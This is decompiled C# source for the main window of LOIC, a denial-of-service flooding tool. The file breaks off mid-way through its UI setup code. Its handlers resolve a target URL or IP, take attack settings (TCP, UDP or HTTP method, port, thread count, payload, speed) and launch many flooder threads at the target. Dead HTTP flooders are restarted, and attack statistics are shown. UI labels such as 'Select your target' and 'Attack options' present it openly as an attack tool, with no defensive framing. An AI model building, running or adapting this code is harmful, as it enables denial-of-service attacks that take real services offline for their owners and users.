using System;
using System.ComponentModel;
using System.Drawing;
using System.Globalization;
using System.Linq;
using System.Net;
using System.Windows.Forms;
using LOIC.Properties;

namespace LOIC;

public class frmMain : Form
{
	private bool attack;

	private bool browser;

	private static IFlooder[] arr;

	private static string sIP;

	private static string sData;

	private static string sSubsite;

	private static int iPort;

	private static int iThreads;

	private static int iProtocol;

	private static int iDelay;

	private static int iTimeout;

	private static bool bResp;

	private static bool intShowStats;

	private IContainer components;

	private GroupBox groupBox1;

	private Button cmdTargetURL;

	private TextBox txtTargetURL;

	private Label label2;

	private Button cmdTargetIP;

	private TextBox txtTargetIP;

	private Label label1;

	private GroupBox groupBox2;

	private TextBox txtTarget;

	private Label label5;

	private Label label3;

	private GroupBox groupBox3;

	private TextBox txtPort;

	private TextBox txtThreads;

	private ComboBox cbMethod;

	private TextBox txtTimeout;

	private Label label10;

	private GroupBox groupBox4;

	private Button cmdAttack;

	private Label label11;

	private GroupBox groupBox5;

	private Label label22;

	private Label label23;

	private Label lbDownloaded;

	private Label lbDownloading;

	private Label lbRequesting;

	private Label lbConnecting;

	private Label lbIdle;

	private Label label12;

	private Label label13;

	private Label label14;

	private Label label15;

	private Label label16;

	private Label lbFailed;

	private Label lbRequested;

	private TextBox txtSubsite;

	private ToolTip TTip;

	private TextBox txtData;

	private Timer tShowStats;

	private Label label19;

	private Label label7;

	private Label label4;

	private Label label6;

	private Label label20;

	private CheckBox chkResp;

	private TrackBar tbSpeed;

	private Label label18;

	private Label label17;

	private Label label9;

	private Label label21;

	private PictureBox pBanner;

	private WebBrowser cBrowser;

	public frmMain()
	{
		InitializeComponent();
	}

	private void frmMain_Load(object sender, EventArgs e)
	{
		((Control)this).Text = $"{Application.ProductName} | When harpoons, air strikes and nukes fails | v. {Application.ProductVersion}";
	}

	private void cmdTargetURL_Click(object sender, EventArgs e)
	{
		//IL_00c4: Unknown result type (might be due to invalid IL or missing references)
		//IL_002f: Unknown result type (might be due to invalid IL or missing references)
		string text = ((Control)txtTargetURL).Text.ToLower();
		if (text.Length == 0)
		{
			frmWtf frmWtf2 = new frmWtf();
			try
			{
				((Control)frmWtf2).Show();
				MessageBox.Show("A URL is fine too...", "What the shit.");
				return;
			}
			finally
			{
				((IDisposable)frmWtf2)?.Dispose();
			}
		}
		if (!text.StartsWith("http://") && !text.StartsWith("https://"))
		{
			text = "http://" + text;
		}
		try
		{
			IPAddress[] addressList = Dns.GetHostEntry(new Uri(text).Host).AddressList;
			((Control)txtTarget).Text = ((addressList.Length > 1) ? addressList[new Random().Next(addressList.Length)] : addressList.First()).ToString();
		}
		catch
		{
			frmWtf frmWtf3 = new frmWtf();
			try
			{
				((Control)frmWtf3).Show();
				MessageBox.Show("Write the complete address", "What the shit.");
			}
			finally
			{
				((IDisposable)frmWtf3)?.Dispose();
			}
		}
	}

	private void cmdTargetIP_Click(object sender, EventArgs e)
	{
		//IL_0028: Unknown result type (might be due to invalid IL or missing references)
		if (((Control)txtTargetIP).Text.Length == 0)
		{
			frmWtf frmWtf2 = new frmWtf();
			try
			{
				((Control)frmWtf2).Show();
				MessageBox.Show("I think you forgot the IP.", "What the shit.");
				return;
			}
			finally
			{
				((IDisposable)frmWtf2)?.Dispose();
			}
		}
		((Control)txtTarget).Text = ((Control)txtTargetIP).Text;
	}

	private void txtTarget_Enter(object sender, EventArgs e)
	{
		((Control)cmdAttack).Focus();
	}

	private void cmdAttack_Click(object sender, EventArgs e)
	{
		//IL_01da: Unknown result type (might be due to invalid IL or missing references)
		if (!attack)
		{
			attack = true;
			try
			{
				sIP = ((Control)txtTarget).Text;
				if (!int.TryParse(((Control)txtPort).Text, out iPort))
				{
					throw new Exception("I don't think ports are supposed to be written like THAT.");
				}
				if (!int.TryParse(((Control)txtThreads).Text, out iThreads))
				{
					throw new Exception("What on earth made you put THAT in the threads field?");
				}
				if (string.IsNullOrEmpty(((Control)txtTarget).Text) || string.Equals(((Control)txtTarget).Text, "N O N E !"))
				{
					throw new Exception("Select a target.");
				}
				iProtocol = 0;
				switch (((Control)cbMethod).Text)
				{
				case "TCP":
					iProtocol = 1;
					break;
				case "UDP":
					iProtocol = 2;
					break;
				case "HTTP":
					iProtocol = 3;
					break;
				default:
					throw new Exception("Select a proper attack method.");
				}
				sData = ((Control)txtData).Text.Replace("\\r", "\r").Replace("\\n", "\n");
				if (string.IsNullOrEmpty(sData) && (iProtocol == 1 || iProtocol == 2))
				{
					throw new Exception("Gonna spam with no contents? You're a wise fellow, aren't ya? o.O");
				}
				if (!((Control)txtSubsite).Text.StartsWith("/") && iProtocol == 3)
				{
					throw new Exception("You have to enter a subsite (for example \"/\")");
				}
				sSubsite = ((Control)txtSubsite).Text;
				if (!int.TryParse(((Control)txtTimeout).Text, out iTimeout))
				{
					throw new Exception("What's up with something like that in the timeout box? =S");
				}
				bResp = chkResp.Checked;
			}
			catch (Exception ex)
			{
				frmWtf frmWtf2 = new frmWtf();
				try
				{
					((Control)frmWtf2).Show();
					MessageBox.Show(ex.Message, "What the shit.");
				}
				finally
				{
					((IDisposable)frmWtf2)?.Dispose();
				}
				attack = false;
				return;
			}
			((Control)cmdAttack).Text = "Stop flooding";
			if (!browser)
			{
				try
				{
					cBrowser.Navigate("https://j.mp/loicweb");
				}
				finally
				{
					browser = true;
				}
			}
			switch (iProtocol)
			{
			case 1:
			case 2:
				arr = (from i in Enumerable.Range(0, iThreads)
					select new XXPFlooder(sIP, iPort, iProtocol, iDelay, bResp, sData)).ToArray();
				break;
			case 3:
				arr = (from i in Enumerable.Range(0, iThreads)
					select new HTTPFlooder(sIP, iPort, sSubsite, bResp, iDelay, iTimeout)).ToArray();
				break;
			}
			IFlooder[] array = arr;
			foreach (IFlooder flooder in array)
			{
				flooder.Start();
			}
			tShowStats.Start();
		}
		else
		{
			attack = false;
			((Control)cmdAttack).Text = "IMMA CHARGIN MAH LAZER";
			IFlooder[] array2 = arr;
			foreach (IFlooder flooder2 in array2)
			{
				flooder2.Stop();
			}
			tShowStats.Stop();
			arr = null;
		}
	}

	private void tShowStats_Tick(object sender, EventArgs e)
	{
		if (intShowStats)
		{
			return;
		}
		intShowStats = true;
		switch (iProtocol)
		{
		case 1:
		case 2:
		{
			int num8 = arr.Cast<XXPFlooder>().Sum((XXPFlooder f) => f.FloodCount);
			((Control)lbRequested).Text = num8.ToString(CultureInfo.InvariantCulture);
			break;
		}
		case 3:
		{
			int num = 0;
			int num2 = 0;
			int num3 = 0;
			int num4 = 0;
			int num5 = 0;
			int num6 = 0;
			int num7 = 0;
			for (int i = 0; i < arr.Length; i++)
			{
				HTTPFlooder hTTPFlooder = (HTTPFlooder)arr[i];
				num5 += hTTPFlooder.Downloaded;
				num6 += hTTPFlooder.Requested;
				num7 += hTTPFlooder.Failed;
				switch (hTTPFlooder.State)
				{
				case ReqState.Ready:
				case ReqState.Completed:
					num++;
					break;
				case ReqState.Connecting:
					num2++;
					break;
				case ReqState.Requesting:
					num3++;
					break;
				case ReqState.Downloading:
					num4++;
					break;
				}
				if (!hTTPFlooder.IsFlooding)
				{
					int downloaded = hTTPFlooder.Downloaded;
					int requested = hTTPFlooder.Requested;
					int failed = hTTPFlooder.Failed;
					HTTPFlooder hTTPFlooder2 = new HTTPFlooder(sIP, iPort, sSubsite, bResp, iDelay, iTimeout);
					hTTPFlooder2.Downloaded = downloaded;
					hTTPFlooder2.Requested = requested;
					hTTPFlooder2.Failed = failed;
					hTTPFlooder = hTTPFlooder2;
					hTTPFlooder.Start();
					arr[i] = hTTPFlooder;
				}
			}
			((Control)lbFailed).Text = num7.ToString(CultureInfo.InvariantCulture);
			((Control)lbRequested).Text = num6.ToString(CultureInfo.InvariantCulture);
			((Control)lbDownloaded).Text = num5.ToString(CultureInfo.InvariantCulture);
			((Control)lbDownloading).Text = num4.ToString(CultureInfo.InvariantCulture);
			((Control)lbRequesting).Text = num3.ToString(CultureInfo.InvariantCulture);
			((Control)lbConnecting).Text = num2.ToString(CultureInfo.InvariantCulture);
			((Control)lbIdle).Text = num.ToString(CultureInfo.InvariantCulture);
			break;
		}
		}
		intShowStats = false;
	}

	private void tbSpeed_ValueChanged(object sender, EventArgs e)
	{
		iDelay = tbSpeed.Value;
		if (arr != null)
		{
			IFlooder[] array = arr;
			foreach (IFlooder flooder in array)
			{
				flooder.Delay = iDelay;
			}
		}
	}

	private void cBrowser_DocumentCompleted(object sender, WebBrowserDocumentCompletedEventArgs e)
	{
		((Control)pBanner).Visible = false;
		((Control)cBrowser).Visible = true;
	}

	protected override void Dispose(bool disposing)
	{
		if (disposing && components != null)
		{
			components.Dispose();
		}
		((Form)this).Dispose(disposing);
	}

	private void InitializeComponent()
	{
		//IL_000c: Unknown result type (might be due to invalid IL or missing references)
		//IL_0016: Expected Obj, but got Unknown
		//IL_0017: Unknown result type (might be due to invalid IL or missing references)
		//IL_0021: Expected Obj, but got Unknown
		//IL_0022: Unknown result type (might be due to invalid IL or missing references)
		//IL_002c: Expected Obj, but got Unknown
		//IL_002d: Unknown result type (might be due to invalid IL or missing references)
		//IL_0037: Expected Obj, but got Unknown
		//IL_0038: Unknown result type (might be due to invalid IL or missing references)
		//IL_0042: Expected Obj, but got Unknown
		//IL_0043: Unknown result type (might be due to invalid IL or missing references)
		//IL_004d: Expected Obj, but got Unknown
		//IL_004e: Unknown result type (might be due to invalid IL or missing references)
		//IL_0058: Expected Obj, but got Unknown
		//IL_0059: Unknown result type (might be due to invalid IL or missing references)
		//IL_0063: Expected Obj, but got Unknown
		//IL_0064: Unknown result type (might be due to invalid IL or missing references)
		//IL_006e: Expected Obj, but got Unknown
		//IL_006f: Unknown result type (might be due to invalid IL or missing references)
		//IL_0079: Expected Obj, but got Unknown
		//IL_007a: Unknown result type (might be due to invalid IL or missing references)
		//IL_0084: Expected Obj, but got Unknown
		//IL_0085: Unknown result type (might be due to invalid IL or missing references)
		//IL_008f: Expected Obj, but got Unknown
		//IL_0090: Unknown result type (might be due to invalid IL or missing references)
		//IL_009a: Expected Obj, but got Unknown
		//IL_009b: Unknown result type (might be due to invalid IL or missing references)
		//IL_00a5: Expected Obj, but got Unknown
		//IL_00a6: Unknown result type (might be due to invalid IL or missing references)
		//IL_00b0: Expected Obj, but got Unknown
		//IL_00b1: Unknown result type (might be due to invalid IL or missing references)
		//IL_00bb: Expected Obj, but got Unknown
		//IL_00bc: Unknown result type (might be due to invalid IL or missing references)
		//IL_00c6: Expected Obj, but got Unknown
		//IL_00c7: Unknown result type (might be due to invalid IL or missing references)
		//IL_00d1: Expected Obj, but got Unknown
		//IL_00d2: Unknown result type (might be due to invalid IL or missing references)
		//IL_00dc: Expected Obj, but got Unknown
		//IL_00dd: Unknown result type (might be due to invalid IL or missing references)
		//IL_00e7: Expected Obj, but got Unknown
		//IL_00e8: Unknown result type (might be due to invalid IL or missing references)
		//IL_00f2: Expected Obj, but got Unknown
		//IL_00f3: Unknown result type (might be due to invalid IL or missing references)
		//IL_00fd: Expected Obj, but got Unknown
		//IL_00fe: Unknown result type (might be due to invalid IL or missing references)
		//IL_0108: Expected Obj, but got Unknown
		//IL_0109: Unknown result type (might be due to invalid IL or missing references)
		//IL_0113: Expected Obj, but got Unknown
		//IL_0114: Unknown result type (might be due to invalid IL or missing references)
		//IL_011e: Expected Obj, but got Unknown
		//IL_011f: Unknown result type (might be due to invalid IL or missing references)
		//IL_0129: Expected Obj, but got Unknown
		//IL_012a: Unknown result type (might be due to invalid IL or missing references)
		//IL_0134: Expected Obj, but got Unknown
		//IL_0135: Unknown result type (might be due to invalid IL or missing references)
		//IL_013f: Expected Obj, but got Unknown
		//IL_0140: Unknown result type (might be due to invalid IL or missing references)
		//IL_014a: Expected Obj, but got Unknown
		//IL_014b: Unknown result type (might be due to invalid IL or missing references)
		//IL_0155: Expected Obj, but got Unknown
		//IL_0156: Unknown result type (might be due to invalid IL or missing references)
		//IL_0160: Expected Obj, but got Unknown
		//IL_0161: Unknown result type (might be due to invalid IL or missing references)
		//IL_016b: Expected Obj, but got Unknown
		//IL_016c: Unknown result type (might be due to invalid IL or missing references)
		//IL_0176: Expected Obj, but got Unknown
		//IL_0177: Unknown result type (might be due to invalid IL or missing references)
		//IL_0181: Expected Obj, but got Unknown
		//IL_0182: Unknown result type (might be due to invalid IL or missing references)
		//IL_018c: Expected Obj, but got Unknown
		//IL_018d: Unknown result type (might be due to invalid IL or missing references)
		//IL_0197: Expected Obj, but got Unknown
		//IL_0198: Unknown result type (might be due to invalid IL or missing references)
		//IL_01a2: Expected Obj, but got Unknown
		//IL_01a3: Unknown result type (might be due to invalid IL or missing references)
		//IL_01ad: Expected Obj, but got Unknown
		//IL_01ae: Unknown result type (might be due to invalid IL or missing references)
		//IL_01b8: Expected Obj, but got Unknown
		//IL_01b9: Unknown result type (might be due to invalid IL or missing references)
		//IL_01c3: Expected Obj, but got Unknown
		//IL_01c4: Unknown result type (might be due to invalid IL or missing references)
		//IL_01ce: Expected Obj, but got Unknown
		//IL_01cf: Unknown result type (might be due to invalid IL or missing references)
		//IL_01d9: Expected Obj, but got Unknown
		//IL_01da: Unknown result type (might be due to invalid IL or missing references)
		//IL_01e4: Expected Obj, but got Unknown
		//IL_01e5: Unknown result type (might be due to invalid IL or missing references)
		//IL_01ef: Expected Obj, but got Unknown
		//IL_01f0: Unknown result type (might be due to invalid IL or missing references)
		//IL_01fa: Expected Obj, but got Unknown
		//IL_01fb: Unknown result type (might be due to invalid IL or missing references)
		//IL_0205: Expected Obj, but got Unknown
		//IL_0206: Unknown result type (might be due to invalid IL or missing references)
		//IL_0210: Expected Obj, but got Unknown
		//IL_0211: Unknown result type (might be due to invalid IL or missing references)
		//IL_021b: Expected Obj, but got Unknown
		//IL_0222: Unknown result type (might be due to invalid IL or missing references)
		//IL_022c: Expected Obj, but got Unknown
		//IL_0233: Unknown result type (might be due to invalid IL or missing references)
		//IL_023d: Expected Obj, but got Unknown
		//IL_023e: Unknown result type (might be due to invalid IL or missing references)
		//IL_0248: Expected Obj, but got Unknown
		//IL_0249: Unknown result type (might be due to invalid IL or missing references)
		//IL_0253: Expected Obj, but got Unknown
		//IL_077f: Unknown result type (might be due to invalid IL or missing references)
		//IL_0789: Expected Obj, but got Unknown
		//IL_0e91: Unknown result type (might be due to invalid IL or missing references)
		//IL_0e9b: Expected Obj, but got Unknown
		//IL_0f5c: Unknown result type (might be due to invalid IL or missing references)
		//IL_0f66: Expected Obj, but got Unknown
		//IL_1024: Unknown result type (might be due to invalid IL or missing references)
		//IL_102e: Expected Obj, but got Unknown
		//IL_10e8: Unknown result type (might be due to invalid IL or missing references)
		//IL_10f2: Expected Obj, but got Unknown
		//IL_11bc: Unknown result type (might be due to invalid IL or missing references)
		//IL_11c6: Expected Obj, but got Unknown
		//IL_12a1: Unknown result type (might be due to invalid IL or missing references)
		//IL_12ab: Expected Obj, but got Unknown
		//IL_149b: Unknown result type (might be due to invalid IL or missing references)
		//IL_14a5: Expected Obj, but got Unknown
		//IL_1eb0: Unknown result type (might be due to invalid IL or missing references)
		//IL_1eba: Expected Obj, but got Unknown
		//IL_1fc5: Unknown result type (might be due to invalid IL or missing references)
		//IL_1fcf: Expected Obj, but got Unknown
		components = new Container();
		groupBox1 = new GroupBox();
		label2 = new Label();
		cmdTargetIP = new Button();
		txtTargetIP = new TextBox();
		label1 = new Label();
		cmdTargetURL = new Button();
		txtTargetURL = new TextBox();
		groupBox2 = new GroupBox();
		txtTarget = new TextBox();
		label5 = new Label();
		label3 = new Label();
		groupBox3 = new GroupBox();
		label21 = new Label();
		label18 = new Label();
		label17 = new Label();
		label9 = new Label();
		label7 = new Label();
		label4 = new Label();
		label6 = new Label();
		label20 = new Label();
		chkResp = new CheckBox();
		txtData = new TextBox();
		txtSubsite = new TextBox();
		txtTimeout = new TextBox();
		txtThreads = new TextBox();
		cbMethod = new ComboBox();
		txtPort = new TextBox();
		tbSpeed = new TrackBar();
		label10 = new Label();
		groupBox4 = new GroupBox();
		cmdAttack = new Button();
		label11 = new Label();
		groupBox5 = new GroupBox();
		label19 = new Label();
		lbFailed = new Label();
		lbRequested = new Label();
		label22 = new Label();
		label23 = new Label();
		lbDownloaded = new Label();
		lbDownloading = new Label();
		lbRequesting = new Label();
		lbConnecting = new Label();
		lbIdle = new Label();
		label12 = new Label();
		label13 = new Label();
		label14 = new Label();
		label15 = new Label();
		label16 = new Label();
		TTip = new ToolTip(components);
		tShowStats = new Timer(components);
		pBanner = new PictureBox();
		cBrowser = new WebBrowser();
		((Control)groupBox1).SuspendLayout();
		((Control)groupBox2).SuspendLayout();
		((Control)groupBox3).SuspendLayout();
		((ISupportInitialize)tbSpeed).BeginInit();
		((Control)groupBox4).SuspendLayout();
		((Control)groupBox5).SuspendLayout();
		((ISupportInitialize)pBanner).BeginInit();
		((Control)this).SuspendLayout();
		((Control)groupBox1).Controls.Add((Control)(object)label2);
		((Control)groupBox1).Controls.Add((Control)(object)cmdTargetIP);
		((Control)groupBox1).Controls.Add((Control)(object)txtTargetIP);
		((Control)groupBox1).Controls.Add((Control)(object)label1);
		((Control)groupBox1).Controls.Add((Control)(object)cmdTargetURL);
		((Control)groupBox1).Controls.Add((Control)(object)txtTargetURL);
		((Control)groupBox1).ForeColor = Color.LightBlue;
		((Control)groupBox1).Location = new Point(212, 12);
		((Control)groupBox1).Name = "groupBox1";
		((Control)groupBox1).Size = new Size(465, 75);
		((Control)groupBox1).TabIndex = 1;
		groupBox1.TabStop = false;
		((Control)groupBox1).Text = "1. Select your target";
		((Control)label2).Location = new Point(6, 51);
		((Control)label2).Name = "label2";
		((Control)label2).Size = new Size(30, 14);
		((Control)label2).TabIndex = 5;
		((Control)label2).Text = "IP";
		label2.TextAlign = (ContentAlignment)64;
		((Control)cmdTargetIP).BackColor = Color.FromArgb(32, 64, 96);
		((Control)cmdTargetIP).ForeColor = Color.Azure;
		((Control)cmdTargetIP).Location = new Point(388, 47);
		((Control)cmdTargetIP).Name = "cmdTargetIP";
		((Control)cmdTargetIP).Size = new Size(71, 22);
		((Control)cmdTargetIP).TabIndex = 4;
		((Control)cmdTargetIP).Text = "Lock on";
		((ButtonBase)cmdTargetIP).UseVisualStyleBackColor = false;
		((Control)cmdTargetIP).Click += cmdTargetIP_Click;
		((Control)txtTargetIP).BackColor = Color.FromArgb(24, 48, 64);
		((TextBoxBase)txtTargetIP).BorderStyle = (BorderStyle)1;
		((Control)txtTargetIP).ForeColor = Color.Azure;
		((Control)txtTargetIP).Location = new Point(42, 48);
		((Control)txtTargetIP).Name = "txtTargetIP";
		((Control)txtTargetIP).Size = new Size(340, 20);
		((Control)txtTargetIP).TabIndex = 3;
		TTip.SetToolTip((Control)(object)txtTargetIP, "If you know your target's IP, enter the IP here and click \"Lock on\"");
		((Control)label1).Location = new Point(6, 23);
		((Control)label1).Name = "label1";
		((Control)label1).Size = new Size(30, 14);
		((Control)label1).TabIndex = 2;
		((Control)label1).Text = "URL";
		label1.TextAlign = (ContentAlignment)64;
		((Control)cmdTargetURL).BackColor = Color.FromArgb(32, 64, 96);
		((Control)cmdTargetURL).ForeColor = Color.Azure;
		((Control)cmdTargetURL).Location = new Point(388, 19);
		((Control)cmdTargetURL).Name = "cmdTargetURL";
		((Control)cmdTargetURL).Size = new Size(71, 22);
		((Control)cmdTargetURL).TabIndex = 2;
		((Control)cmdTargetURL).Text = "Lock on";
		((ButtonBase)cmdTargetURL).UseVisualStyleBackColor = false;
		((Control)cmdTargetURL).Click += cmdTargetURL_Click;
		((Control)txtTargetURL).BackColor = Color.FromArgb(24, 48, 64);
		((TextBoxBase)txtTargetURL).BorderStyle = (BorderStyle)1;
		((Control)txtTargetURL).ForeColor = Color.Azure;
		((Control)txtTargetURL).Location = new Point(42, 20);
		((Control)txtTargetURL).Name = "txtTargetURL";
		((Control)txtTargetURL).Size = new Size(340, 20);
		((Control)txtTargetURL).TabIndex = 1;
		TTip.SetToolTip((Control)(object)txtTargetURL, "If you don't know your target's IP, enter a URL here and click \"Lock on\"");
		((Control)groupBox2).Controls.Add((Control)(object)txtTarget);
		((Control)groupBox2).ForeColor = Color.LightBlue;
		((Control)groupBox2).Location = new Point(212, 116);
		((Control)groupBox2).Name = "groupBox2";
		((Control)groupBox2).Size = new Size(758, 106);
		((Control)groupBox2).TabIndex = 3;
		groupBox2.TabStop = false;
		((Control)groupBox2).Text = "Selected target";
		((Control)txtTarget).BackColor = Color.FromArgb(24, 48, 64);
		((TextBoxBase)txtTarget).BorderStyle = (BorderStyle)1;
		((Control)txtTarget).Font = new Font("Arial", 48f, (FontStyle)3, (GraphicsUnit)3, (byte)0);
		((Control)txtTarget).ForeColor = Color.Azure;
		((Control)txtTarget).Location = new Point(6, 19);
		((Control)txtTarget).Name = "txtTarget";
		((Control)txtTarget).Size = new Size(746, 81);
		((Control)txtTarget).TabIndex = 1;
		((Control)txtTarget).TabStop = false;
		((Control)txtTarget).Text = "N O N E !";
		txtTarget.TextAlign = (HorizontalAlignment)2;
		TTip.SetToolTip((Control)(object)txtTarget, "The currently selected target");
		((Control)txtTarget).Enter += txtTarget_Enter;
		((Control)label5).Location = new Point(212, 90);
		((Control)label5).Name = "label5";
		((Control)label5).Size = new Size(23, 23);
		((Control)label5).TabIndex = 7;
		((Control)label3).Location = new Point(212, 232);
		((Control)label3).Name = "label3";
		((Control)label3).Size = new Size(23, 23);
		((Control)label3).TabIndex = 8;
		((Control)groupBox3).Controls.Add((Control)(object)label21);
		((Control)groupBox3).Controls.Add((Control)(object)label18);
		((Control)groupBox3).Controls.Add((Control)(object)label17);
		((Control)groupBox3).Controls.Add((Control)(object)label9);
		((Control)groupBox3).Controls.Add((Control)(object)label7);
		((Control)groupBox3).Controls.Add((Control)(object)label4);
		((Control)groupBox3).Controls.Add((Control)(object)label6);
		((Control)groupBox3).Controls.Add((Control)(object)label20);
		((Control)groupBox3).Controls.Add((Control)(object)chkResp);
		((Control)groupBox3).Controls.Add((Control)(object)txtData);
		((Control)groupBox3).Controls.Add((Control)(object)txtSubsite);
		((Control)groupBox3).Controls.Add((Control)(object)txtTimeout);
		((Control)groupBox3).Controls.Add((Control)(object)txtThreads);
		((Control)groupBox3).Controls.Add((Control)(object)cbMethod);
		((Control)groupBox3).Controls.Add((Control)(object)txtPort);
		((Control)groupBox3).Controls.Add((Control)(object)tbSpeed);
		((Control)groupBox3).ForeColor = Color.LightBlue;
		((Control)groupBox3).Location = new Point(212, 258);
		((Control)groupBox3).Name = "groupBox3";
		((Control)groupBox3).Size = new Size(758, 112);
		((Control)groupBox3).TabIndex = 4;
		groupBox3.TabStop = false;
		((Control)groupBox3).Text = "3. Attack options";
		((Control)label21).BackColor = Color.Azure;
		((Control)label21).Location = new Point(6, 61);
		((Control)label21).Name = "label21";
		((Control)label21).Size = new Size(746, 1);
		((Control)label21).TabIndex = 27;
		label21.TextAlign = (ContentAlignment)32;
		((Control)label18).Location = new Point(359, 16);
		((Control)label18).Name = "label18";
		((Control)label18).Size = new Size(393, 15);
		((Control)label18).TabIndex = 25;
		((Control)label18).Text = "TCP / UDP message";
		label18.TextAlign = (ContentAlignment)32;
		((Control)label17).Location = new Point(62, 16);
		((Control)label17).Name = "label17";
		((Control)label17).Size = new Size(291, 15);
		((Control)label17).TabIndex = 24;
		((Control)label17).Text = "HTTP Subsite";
		label17.TextAlign = (ContentAlignment)32;
		((Control)label9).Location = new Point(6, 16);
		((Control)label9).Name = "label9";
		((Control)label9).Size = new Size(50, 15);
		((Control)label9).TabIndex = 23;
		((Control)label9).Text = "Timeout";
		label9.TextAlign = (ContentAlignment)32;
		((Control)label7).Location = new Point(168, 94);
		((Control)label7).Name = "label7";
		((Control)label7).Size = new Size(75, 15);
		((Control)label7).TabIndex = 22;
		((Control)label7).Text = "Threads";
		label7.TextAlign = (ContentAlignment)32;
		((Control)label4).Location = new Point(87, 94);
		((Control)label4).Name = "label4";
		((Control)label4).Size = new Size(75, 15);
		((Control)label4).TabIndex = 21;
		((Control)label4).Text = "Method";
		label4.TextAlign = (ContentAlignment)32;
		((Control)label6).Location = new Point(6, 94);
		((Control)label6).Name = "label6";
		((Control)label6).Size = new Size(75, 15);
		((Control)label6).TabIndex = 20;
		((Control)label6).Text = "Port";
		label6.TextAlign = (ContentAlignment)32;
		((Control)label20).Location = new Point(362, 94);
		((Control)label20).Name = "label20";
		((Control)label20).Size = new Size(390, 15);
		((Control)label20).TabIndex = 18;
		((Control)label20).Text = "<= faster     Speed     slower =>";
		label20.TextAlign = (ContentAlignment)32;
		((Control)chkResp).AutoSize = true;
		chkResp.Checked = true;
		chkResp.CheckState = (CheckState)1;
		((Control)chkResp).Location = new Point(249, 72);
		((Control)chkResp).Name = "chkResp";
		((Control)chkResp).Size = new Size(91, 18);
		((Control)chkResp).TabIndex = 7;
		((Control)chkResp).Text = "Wait for reply";
		TTip.SetToolTip((Control)(object)chkResp, "Don't disconnect before the server's started to answer");
		((ButtonBase)chkResp).UseVisualStyleBackColor = true;
		((Control)txtData).BackColor = Color.FromArgb(24, 48, 64);
		((TextBoxBase)txtData).BorderStyle = (BorderStyle)1;
		((Control)txtData).Font = new Font("Arial", 8.25f, (FontStyle)0, (GraphicsUnit)3, (byte)0);
		((Control)txtData).ForeColor = Color.Azure;
		((Control)txtData).Location = new Point(359, 34);
		((Control)txtData).Name = "txtData";
		((Control)txtData).Size = new Size(393, 20);
		((Control)txtData).TabIndex = 3;
		((Control)txtData).Text = "A cat is fine too. Desudesudesu~";
		txtData.TextAlign = (HorizontalAlignment)2;
		TTip.SetToolTip((Control)(object)txtData, "The data to send in TCP/UDP mode");
		((Control)txtSubsite).BackColor = Color.FromArgb(24, 48, 64);
		((TextBoxBase)txtSubsite).BorderStyle = (BorderStyle)1;
		((Control)txtSubsite).Font = new Font("Arial", 8.25f, (FontStyle)0, (GraphicsUnit)3, (byte)0);
		((Control)txtSubsite).ForeColor = Color.Azure;
		((Control)txtSubsite).Location = new Point(62, 34);
		((Control)txtSubsite).Name = "txtSubsite";
		((Control)txtSubsite).Size = new Size(291, 20);
		((Control)txtSubsite).TabIndex = 2;
		((Control)txtSubsite).Text = "/";
		txtSubsite.TextAlign = (HorizontalAlignment)2;
		TTip.SetToolTip((Control)(object)txtSubsite, "What subsite to target (when using HTTP as type)");
		((Control)txtTimeout).BackColor = Color.FromArgb(24, 48, 64);
		((TextBoxBase)txtTimeout).BorderStyle = (BorderStyle)1;
		((Control)txtTimeout).Font = new Font("Arial", 8.25f, (FontStyle)0, (GraphicsUnit)3, (byte)0);
		((Control)txtTimeout).ForeColor = Color.Azure;
		((Control)txtTimeout).Location = new Point(6, 34);
		((Control)txtTimeout).Name = "txtTimeout";
		((Control)txtTimeout).Size = new Size(50, 20);
		((Control)txtTimeout).TabIndex = 1;
		((Control)txtTimeout).Text = "9001";
		txtTimeout.TextAlign = (HorizontalAlignment)2;
		TTip.SetToolTip((Control)(object)txtTimeout, "Max time to wait for a response");
		((Control)txtThreads).BackColor = Color.FromArgb(24, 48, 64);
		((TextBoxBase)txtThreads).BorderStyle = (BorderStyle)1;
		((Control)txtThreads).Font = new Font("Arial", 8.25f, (FontStyle)0, (GraphicsUnit)3, (byte)0);
		((Control)txtThreads).ForeColor = Color.Azure;
		((Control)txtThreads).Location = new Point(168, 71);
		((Control)txtThreads).Name = "txtThreads";
		((Control)txtThreads).Size = new Size(75, 20);
		((Control)txtThreads).TabIndex = 6;
		((Control)txtThreads).Text = "10";
		txtThreads.TextAlign = (HorizontalAlignment)2;
		TTip.SetToolTip((Control)(object)txtThreads, "How many users LOIC should emulate");
		((Control)cbMethod).BackColor = Color.FromArgb(24, 48, 64);
		cbMethod.DropDownStyle = (ComboBoxStyle)2;
		cbMethod.FlatStyle = (FlatStyle)1;
		((Control)cbMethod).Font = new Font("Arial", 8.25f, (FontStyle)0, (GraphicsUnit)3, (byte)0);
		((Control)cbMethod).ForeColor = Color.Azure;
		((ListControl)cbMethod).FormattingEnabled = true;
		cbMethod.Items.AddRange(new object[3] { "TCP", "UDP", "HTTP" });
		((Control)cbMethod).Location = new Point(87, 69);
		((Control)cbMethod).Name = "cbMethod";
		((Control)cbMethod).Size = new Size(75, 22);
		((Control)cbMethod).TabIndex = 5;
		TTip.SetToolTip((Control)(object)cbMethod, "What type of attack to launch");
		((Control)txtPort).BackColor = Color.FromArgb(24, 48, 64);
		((TextBoxBase)txtPort).BorderStyle = (BorderStyle)1;
		((Control)txtPort).Font = new Font("Arial", 8.25f, (FontStyle)0, (GraphicsUnit)3, (byte)0);
		((Control)txtPort).ForeColor = Color.Azure;
		((Control)txtPort).Location = new Point(6, 70);
		((Control)txtPort).Name = "txtPort";
		((Control)txtPort).Size = new Size(75, 20);
		((Control)txtPort).TabIndex = 4;
		((Control)txtPort).Text = "80";
		txtPort.TextAlign = (HorizontalAlignment)2;
		TTip.SetToolTip((Control)(object)txtPort, "What port to attack (regular websites use 80)");
		((Control)tbSpeed).Location = new Point(362, 65);
		tbSpeed.Maximum = 20;
		((Control)tbSpeed).Name = "tbSpeed";
		((Control)tbSpeed).Size = new Size(390, 45);
		((Control)tbSpeed).TabIndex = 8;
		tbSpeed.ValueChanged += tbSpeed_ValueChanged;
		((Control)label10).Location = new Point(683, 9);
		((Control)label10).Name = "label10";
		((Control)label10).Size = new Size(23, 23);
		((Control)label10).TabIndex = 9;
		((Control)groupBox4).Controls.Add((Control)(object)cmdAttack);
		((Control)groupBox4).ForeColor = Color.LightBlue;
		((Control)groupBox4).Location = new Point(712, 12);
		((Control)groupBox4).Name = "groupBox4";
		((Control)groupBox4).Size = new Size(258, 75);
		((Control)groupBox4).TabIndex = 2;
		groupBox4.TabStop = false;
		((Control)groupBox4).Text = "2. Ready?";
